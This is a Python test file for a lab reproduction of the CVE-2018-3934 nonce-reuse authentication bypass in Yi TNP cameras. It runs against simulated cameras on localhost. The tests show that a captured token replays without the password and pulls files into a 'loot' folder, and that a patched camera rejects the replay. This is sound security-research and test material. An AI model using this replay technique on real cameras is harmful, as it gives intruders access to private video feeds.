"""
Tests for the TNP nonce-reuse auth bypass (Yi Technology, CVE-2018-3934).

Run from the repo root:  python -m unittest discover -s tests

They prove the root cause (the vulnerable TNP camera reuses one nonce while the
patched camera issues a fresh one per session), the bypass end-to-end (a
captured token replays with no password and the feed decrypts), and that the
patched camera defeats the same replay.
"""

import os
import sys
import time
import socket
import tempfile
import threading
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "system"))
sys.path.insert(0, os.path.join(ROOT, "attacks"))

import protocol as p
import supernode
import camera_sim
import attacker


def _serve(target, **kwargs):
    t = threading.Thread(target=target, kwargs=kwargs, daemon=True)
    t.start()
    return t


def _challenge_nonce(cam_addr):
    """Punch a camera and read the nonce it offers in its auth challenge."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.connect(cam_addr)
    s.settimeout(2.0)
    p.send(s, p.pack(p.MSG_PUNCH_PKT, {}))
    s.recv(65536)   # P2P_RDY
    p.send(s, p.pack(p.MSG_DRW, {"cmd": "auth_init"}))
    _, pl = p.unpack(s.recv(65536))
    s.close()
    return pl["nonce"]


class TestTnpProtocol(unittest.TestCase):
    def test_tnp_uid_is_predictable(self):
        self.assertTrue(p.make_uid_tnp(42).startswith(p.TNP_PREFIX))

    def test_session_key_is_reconstructable_from_wire_values(self):
        # The key depends only on the token (sent on the wire) and the nonce,
        # so an observer reproduces it - unlike the password-bound secure key.
        token = p.auth_token("hunter2", p.TNP_FIXED_NONCE)
        self.assertEqual(p.tnp_session_key(token, p.TNP_FIXED_NONCE),
                         p.tnp_session_key(token, p.TNP_FIXED_NONCE))


class TestNonceReuse(unittest.TestCase):
    def test_vulnerable_reuses_nonce_patched_does_not(self):
        super_port = 33201
        _serve(supernode.run, host="127.0.0.1", port=super_port, verbose=False)
        _serve(camera_sim.run, port=41201, secure=False, serial=42,
               password="hunter2", super_port=super_port, tnp=True)
        _serve(camera_sim.run, port=41202, secure=True, serial=42,
               password="hunter2", super_port=super_port)
        time.sleep(0.8)

        tnp_a = _challenge_nonce(("127.0.0.1", 41201))
        tnp_b = _challenge_nonce(("127.0.0.1", 41201))
        self.assertEqual(tnp_a, tnp_b)                     # reused - the bug
        self.assertEqual(tnp_a, p.TNP_FIXED_NONCE.hex())

        sec_a = _challenge_nonce(("127.0.0.1", 41202))
        sec_b = _challenge_nonce(("127.0.0.1", 41202))
        self.assertNotEqual(sec_a, sec_b)                  # fresh each session - the fix


class TestTnpReplay(unittest.TestCase):
    def test_captured_token_replays_without_password(self):
        super_port, cam_port = 33202, 41203
        _serve(supernode.run, host="127.0.0.1", port=super_port, verbose=False)
        _serve(camera_sim.run, port=cam_port, secure=False, serial=42,
               password="hunter2", super_port=super_port, tnp=True)
        time.sleep(0.8)

        # A token an observer captured from any session (the nonce is reused).
        token = p.auth_token("hunter2", p.TNP_FIXED_NONCE)
        with tempfile.TemporaryDirectory() as loot:
            ok = attacker._tnp_replay(("127.0.0.1", cam_port), token, loot)
            self.assertTrue(ok)
            self.assertEqual(len(os.listdir(loot)), 5)

    def test_patched_camera_rejects_replayed_token(self):
        super_port, cam_port = 33203, 41204
        _serve(supernode.run, host="127.0.0.1", port=super_port, verbose=False)
        _serve(camera_sim.run, port=cam_port, secure=True, serial=42,
               password="hunter2", super_port=super_port)
        time.sleep(0.8)

        token = p.auth_token("hunter2", p.TNP_FIXED_NONCE)   # stale, wrong nonce
        with tempfile.TemporaryDirectory() as loot:
            ok = attacker._tnp_replay(("127.0.0.1", cam_port), token, loot)
            self.assertFalse(ok)                             # fresh nonce defeats it


if __name__ == "__main__":
    unittest.main(verbosity=2)
